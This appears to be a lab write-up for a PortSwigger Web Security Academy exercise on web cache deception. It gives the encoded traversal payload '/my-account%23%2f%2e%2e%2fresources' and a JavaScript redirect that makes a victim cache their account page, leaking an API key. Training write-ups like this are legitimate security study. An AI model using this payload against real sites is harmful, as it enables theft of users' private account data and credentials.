---
description: >-
  Web Cache Deception via Cache Server-Side Normalization notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: shield-halved
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Web Cache Deception via Cache Server-Side Normalization

### Exploiting Cache Server Normalization for Web Cache Deception

{% embed URL="https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-cache-server-normalization" %}

#### Objective of the Lab

Recover the ** API key** from user **carlos** by abusing a **URL normalization behavior** (difference of interpretation between application and cache server). /
Connection available: **wiener:peter**.

{% embed URL="https://portswigger.net/web-security/web-cache-deception/wcd-lab-delimiter-list" %}

#### Initial Observation

We test static suffixes to trigger a cache:

* Test request:

```bash
GET /my-account~test.js
```

There are different responses according to certain characters, and the server accepts:

* `#`
* `?`
* `%23` (URL encoding for `#`)
* `%3f` (URL encoding for `?`)

<figure><img src="../../.gitbook/assets/{7EA33773-EA97-4E65-8E3C-9B67B911E404}.png" alt=""><figcaption></figcaption></figure>

#### Interesting Endpoint Also Cached

The resource directory also seems to be hidden:

```http
GET /resources/ HTTP/2
```

This is useful because we will try to point the cache to `/resources` while keeping a route interpreted on the app as `/my-account`.

<figure><img src="../../.gitbook/assets/{7F170BB2-692C-4C03-AFDB-A93F867CD2FC}.png" alt=""><figcaption></figcaption></figure>

#### Technique: Fragment + Cross (with Normalization)

A URL is built where the application continues to process **/my-account**, but where the cache normalizes/interprets the sequence to result in **/resources**.

Tests :

```bash
GET /my-account#/../resources
# Encoded version (celle qui “passe” le mieux ici)
GET /my-account%23%2f%2e%2e%2fresources
```

The key point: **The cache server appreciates the URL-encoded version**, which triggers the expected behavior.

<figure><img src="../../.gitbook/assets/{32BEC397-C36D-4B08-80BA-C8669DA6BD40}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation: Forcing the Victim to Cache the Page

Since the exploit server, the victim is redirected to the trapped URL:

{% code overflow="wrap" %}
```javascript
<script>
    document.location = "https://0abe00b00342ae8780a1bcdf00f10008.web-security-academy.net/my-account%23%2f%2e%2e%2fresources";
</script>
```
{% endcode %}

#### Result

Once the victim has passed through this URL, the resource served from the cache is recovered and the ** carlos API key** is obtained, which validates the lab.

<figure><img src="../../.gitbook/assets/{894F3806-E4A6-4A0C-8C5E-266C61681C7D}.png" alt=""><figcaption></figcaption></figure>
